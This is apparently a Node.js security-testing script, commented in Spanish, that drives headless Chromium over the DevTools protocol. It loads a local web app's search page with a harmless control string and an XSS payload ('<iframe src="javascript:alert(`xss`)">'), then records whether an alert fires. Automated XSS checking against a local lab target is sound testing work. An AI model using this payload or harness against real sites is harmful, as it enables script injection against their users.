// Abre la búsqueda en Chromium sin ventana y detecta si salta un alert().
import { spawn } from "node:child_process";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
const BASE = "http://localhost:3000";
const perfil = mkdtempSync(join(tmpdir(), "wapt-xss-"));
const proxy = process.env.PROXY ? [`--proxy-server=${process.env.PROXY}`, "--proxy-bypass-list=<-loopback>"] : [];
const nav = spawn(process.env.CHROMIUM ?? "chromium", ["--headless=new", "--remote-debugging-port=0",
  "--no-first-run", `--user-data-dir=${perfil}`, ...proxy, "about:blank"], { stdio: ["ignore", "ignore", "pipe"] });
const pausa = (ms) => new Promise((r) => setTimeout(r, ms));
try {
  const puerto = await new Promise((ok, mal) => {
    let s = ""; setTimeout(() => mal(new Error("Chromium no arrancó")), 15000).unref();
    nav.on("error", mal);
    nav.stderr.on("data", (d) => { s += d; const m = s.match(/127\.0\.0\.1:(\d+)/); if (m) ok(m[1]); });
  });
  const pag = (await (await fetch(`http://127.0.0.1:${puerto}/json`)).json()).find((t) => t.type === "page");
  const ws = new WebSocket(pag.webSocketDebuggerUrl); await new Promise((r) => (ws.onopen = r));
  let id = 0, avisos = [];
  const cdp = (method, params = {}) => ws.send(JSON.stringify({ id: ++id, method, params }));
  ws.onmessage = ({ data }) => { const m = JSON.parse(data);
    if (m.method === "Page.javascriptDialogOpening") { avisos.push(m.params.message); cdp("Page.handleJavaScriptDialog", { accept: true }); } };
  cdp("Page.enable");
  const probar = async (nombre, q) => { avisos = []; cdp("Page.navigate", { url: "about:blank" }); await pausa(500);
    cdp("Page.navigate", { url: `${BASE}/#/search?q=${encodeURIComponent(q)}` }); await pausa(7000);
    console.log(`${nombre} ${q} -> ${avisos.length ? `alert("${avisos[0]}")` : "sin ejecución"}`); };
  await probar("CONTROL", "csxss123");
  await probar("ATAQUE ", '<iframe src="javascript:alert(`xss`)">');
  ws.close();
} finally { nav.kill(); await pausa(800); rmSync(perfil, { recursive: true, force: true, maxRetries: 5 }); }
